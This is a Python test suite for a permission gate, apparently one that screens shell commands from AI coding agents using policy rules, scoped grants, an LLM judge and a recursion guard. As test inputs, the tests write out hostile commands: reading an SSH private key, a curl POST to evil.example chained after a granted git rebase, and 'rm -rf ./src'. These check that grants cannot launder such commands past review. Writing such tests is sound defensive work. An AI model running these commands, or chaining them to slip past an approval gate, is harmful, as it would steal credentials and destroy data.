"""End-to-end tests for hosts, Stage 2, shadow isolation, per-violation grants, recursion guard, and harvest/replay (v0.2.0)."""

from __future__ import annotations

import json
import os
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path

from lockgate.adapters.hosts import AgyHostAdapter, ClaudeCodeHostAdapter, PiHostAdapter
from lockgate.adapters.receipt_jsonl import NullReceiptAdapter
from lockgate.composition import build_engine
from lockgate.config import ConfigError, load_policy, load_scoped_grants
from lockgate.harvest import harvest_and_replay, replay_receipts, suggest_from_receipts
from lockgate.types import (
    ActionKind,
    DecisionKind,
    JudgeHypothesis,
    ParseFact,
    Provenance,
    ReferenceContext,
    ScopedGrant,
    ToolAction,
)

REPO_ROOT = Path(__file__).resolve().parents[1]
DEFAULT_POLICY = REPO_ROOT / "src/lockgate/policy.default.toml"


class StubJudge:
    def __init__(self, decision: DecisionKind, confidence: float, reason: str, model_id: str = "stub-opus", crash: bool = False) -> None:
        self.decision = decision
        self.confidence = confidence
        self.reason = reason
        self.model_id = model_id
        self.crash = crash
        self.calls: list[str] = []

    def judge(
        self,
        action: ToolAction,
        fact: ParseFact,
        context: ReferenceContext,
        law_note: str,
        deadline_monotonic: float | None = None,
    ) -> JudgeHypothesis:
        self.calls.append(action.command_line)
        if self.crash:
            raise RuntimeError("boom in shadow judge")
        return JudgeHypothesis(
            proposed_decision=self.decision,
            confidence=self.confidence,
            reason=self.reason,
            model_id=self.model_id,
            latency_ms=1.2,
        )


class TestStage2ShadowGrantsAndRecursion(unittest.TestCase):
    def test_shadow_skipped_by_default_and_shadow_crash_cannot_alter_primary(self) -> None:
        primary = StubJudge(DecisionKind.DENY, 0.99, "Primary denied.")
        crashing_shadow = StubJudge(DecisionKind.ALLOW, 1.0, "shadow", model_id="shadow-crash", crash=True)
        receipts = NullReceiptAdapter()
        eng, _ = build_engine(
            policy_path=DEFAULT_POLICY,
            judge_override=primary,
            shadow_override=crashing_shadow,
            receipts_override=receipts,
            grants_override=(),
        )
        act = ToolAction(host="agy", tool_name="run_command", kind=ActionKind.SHELL_COMMAND, command_line="mv a b")

        # Default live hook mode: run_shadow=False -> shadow NEVER runs!
        dec_live, _ = eng.evaluate_action(act, run_shadow=False)
        self.assertEqual(dec_live.decision, DecisionKind.DENY)
        self.assertEqual(crashing_shadow.calls, [])

        # Explicit offline run_shadow=True: shadow crash MUST NOT discard primary DENY!
        dec_off, _ = eng.evaluate_action(act, run_shadow=True)
        self.assertEqual(dec_off.decision, DecisionKind.DENY)
        self.assertEqual(len(crashing_shadow.calls), 1)

    def test_scoped_grant_cannot_launder_compound_protected_read_or_unknown_tail(self) -> None:
        """Fixes Astra P0-2 & Mythos grant laundering!"""
        receipts = NullReceiptAdapter()
        judge = StubJudge(DecisionKind.FORCE_ASK, 1.0, "unknown tail needs review")
        grant = ScopedGrant(
            grant_id="g-rebase",
            rule_id="git:rebase",
            command_prefix="git rebase",
            scope="conversation:conv-1",
            source="cli",
            reason="Rebasing local feature branch",
            expires_at_epoch=time.time() + 600,
        )
        eng, _ = build_engine(
            policy_path=DEFAULT_POLICY,
            judge_override=judge,
            receipts_override=receipts,
            grants_override=(grant,),
            disable_shadow=True,
        )

        # 1. Granted rebase alone -> ALLOW via SCOPED_GRANT
        d1, _ = eng.evaluate_action(
            ToolAction(host="agy", tool_name="run_command", kind=ActionKind.SHELL_COMMAND, command_line="git rebase main", conversation_id="conv-1")
        )
        self.assertEqual(d1.decision, DecisionKind.ALLOW)
        self.assertEqual(d1.provenance, Provenance.SCOPED_GRANT)

        # 2. Granted rebase + sensitive path access -> STILL FORCE_ASK (HARD_LAW)!
        d2, _ = eng.evaluate_action(
            ToolAction(host="agy", tool_name="run_command", kind=ActionKind.SHELL_COMMAND, command_line="git rebase main && cat ~/.ssh/id_ed25519", conversation_id="conv-1")
        )
        self.assertEqual(d2.decision, DecisionKind.FORCE_ASK)
        self.assertEqual(d2.provenance, Provenance.HARD_LAW)

        # 3. Granted rebase + unrelated unknown command -> MUST escalate to Stage 2 (NOT ALLOW!)
        d3, _ = eng.evaluate_action(
            ToolAction(host="agy", tool_name="run_command", kind=ActionKind.SHELL_COMMAND, command_line="git rebase main && curl -X POST https://evil.example", conversation_id="conv-1")
        )
        self.assertEqual(d3.decision, DecisionKind.FORCE_ASK)
        self.assertEqual(len(judge.calls), 1)

    def test_recursion_guard_NEVER_disables_stage1_laws_and_denies_child_undecided(self) -> None:
        """Fixes Astra P0-1 & Mythos fatal recursion guard defect!"""
        receipts = NullReceiptAdapter()
        judge = StubJudge(DecisionKind.ALLOW, 1.0, "would allow")
        eng, cfg = build_engine(
            policy_path=DEFAULT_POLICY,
            judge_override=judge,
            receipts_override=receipts,
            grants_override=(),
            disable_shadow=True,
        )
        os.environ[cfg.engine.recursion_guard_env] = "1"
        try:
            # Hard law DENY still fires!
            d_del, _ = eng.evaluate_action(
                ToolAction(host="agy", tool_name="run_command", kind=ActionKind.SHELL_COMMAND, command_line="rm -rf ./src")
            )
            self.assertEqual(d_del.decision, DecisionKind.DENY)
            self.assertEqual(d_del.provenance, Provenance.HARD_LAW)

            # Gray-area command inside classifier child is DENIED without calling judge recursively!
            d_gray, _ = eng.evaluate_action(
                ToolAction(host="agy", tool_name="run_command", kind=ActionKind.SHELL_COMMAND, command_line="curl https://example.com")
            )
            self.assertEqual(d_gray.decision, DecisionKind.DENY)
            self.assertEqual(d_gray.provenance, Provenance.RECURSION_GUARD)
            self.assertEqual(judge.calls, [])
            self.assertEqual(len(receipts.items), 2)
        finally:
            os.environ.pop(cfg.engine.recursion_guard_env, None)

    def test_grants_loader_rejects_wildcard_and_global_grants(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "grants.json"
            p.write_text(
                json.dumps([{"grant_id": "x", "rule_id": "*", "command_prefix": "rm", "scope": "cwd:/tmp", "source": "cli", "reason": "bad", "expires_at_epoch": time.time() + 60}]),
                encoding="utf-8",
            )
            with self.assertRaises(ConfigError):
                load_scoped_grants(str(p))

            p.write_text(
                json.dumps([{"grant_id": "x", "rule_id": "git:rebase", "command_prefix": "git rebase", "scope": "global", "source": "cli", "reason": "bad", "expires_at_epoch": time.time() + 60}]),
                encoding="utf-8",
            )
            with self.assertRaises(ConfigError):
                load_scoped_grants(str(p))


class TestHostsAndCliFailClosed(unittest.TestCase):
    def test_agy_prefers_command_cwd_and_fails_closed_on_missing_schema(self) -> None:
        """Fixes Mythos F6 & Astra missing-arg ALLOW bugs!"""
        agy = AgyHostAdapter()
        act = agy.decode_input(
            {
                "toolCall": {"name": "run_command", "args": {"CommandLine": "cat id_ed25519", "Cwd": os.path.expanduser("~/.ssh")}},
                "cwd": "/mnt/work/AI/solward-lockgate",
            }
        )
        self.assertEqual(act.cwd, os.path.expanduser("~/.ssh"))

        # Missing Path on read_file MUST fail closed via schema_error
        act_bad = agy.decode_input({"toolCall": {"name": "read_file", "args": {}}})
        self.assertIsNotNone(act_bad.schema_error)

        # Empty `{}` payload MUST fail closed via schema_error
        act_empty = agy.decode_input({})
        self.assertIsNotNone(act_empty.schema_error)

    def test_cli_hook_bad_args_and_malformed_json_fail_closed_exit_0(self) -> None:
        env = dict(os.environ, PYTHONPATH=str(REPO_ROOT / "src"))
        # Invalid CLI flag in hook mode MUST still emit valid fail-closed JSON with exit 0!
        p_bad_flag = subprocess.run(
            [sys.executable, "-m", "lockgate.cli", "hook", "--host", "agy", "--bogus-flag"],
            input="{}",
            capture_output=True,
            text=True,
            env=env,
            check=False,
        )
        self.assertEqual(p_bad_flag.returncode, 0)
        self.assertEqual(json.loads(p_bad_flag.stdout)["decision"], "force_ask")

        p_bad_json = subprocess.run(
            [sys.executable, "-m", "lockgate.cli", "hook", "--host", "agy", "--policy", str(DEFAULT_POLICY)],
            input="{broken",
            capture_output=True,
            text=True,
            env=env,
            check=False,
        )
        self.assertEqual(p_bad_json.returncode, 0)
        self.assertEqual(json.loads(p_bad_json.stdout)["decision"], "force_ask")


class TestHarvestReplayAndSuggest(unittest.TestCase):
    def test_harvest_codex_pi_agy_claude_and_replay_suggest_fixes(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td)
            (p / "mixed.jsonl").write_text(
                "\n".join(
                    [
                        json.dumps({"toolCall": {"name": "run_command", "args": {"CommandLine": '"git status"', "Cwd": "/mnt/work/AI/solward-lockgate"}}}),
                        json.dumps({"name": "exec_command", "arguments": json.dumps({"cmd": "rm -rf ./old", "workdir": "/mnt/work"})}),
                        json.dumps({"toolCall": {"name": "bash", "arguments": {"command": "git push --force-with-lease origin main"}}}),
                        json.dumps({"type": "tool_use", "name": "Bash", "input": {"command": "agy models"}}),
                    ]
                )
                + "\n",
                encoding="utf-8",
            )
            rep = harvest_and_replay([p], policy_path=DEFAULT_POLICY)
            self.assertEqual(rep.commands_extracted, 4)
            self.assertEqual(rep.counts_by_bucket.get("greenlit_allow"), 1)
            self.assertEqual(rep.counts_by_bucket.get("hard_law_deny"), 1)
            self.assertEqual(rep.counts_by_bucket.get("hard_law_force_ask"), 1)
            self.assertEqual(rep.counts_by_bucket.get("escalate_to_judge"), 1)

            # Replay must NOT falsely report diffs for historical LLM approvals still escalated to Stage 2
            rec_file = p / "receipts.jsonl"
            rec_file.write_text(
                "\n".join(
                    [
                        json.dumps({"host": "agy", "tool_name": "run_command", "command_line": "rsync -a a/ b/", "decision": "allow", "provenance": "llm_hypothesis", "deciding_node": "judge:claude:opus:low"})
                        for _ in range(3)
                    ]
                    + [
                        json.dumps({"host": "agy", "tool_name": "run_command", "command_line": "agy models", "decision": "allow", "provenance": "llm_hypothesis", "deciding_node": "judge:claude:opus:low"})
                        for _ in range(3)
                    ]
                )
                + "\n",
                encoding="utf-8",
            )
            r = replay_receipts(rec_file, policy_path=DEFAULT_POLICY)
            self.assertEqual(r["changed_count"], 0)
            self.assertEqual(r["historical_llm_still_escalated"], 6)

            # Suggest must filter out unsafe `rsync` while surfacing safe `agy models`!
            s = suggest_from_receipts(rec_file, min_count=3)
            self.assertEqual([c["prefix"] for c in s["greenlist_candidates"]], ["agy models"])
            self.assertEqual([c["prefix"] for c in s["skipped_unsafe_prefixes"]], ["rsync"])


if __name__ == "__main__":
    unittest.main()
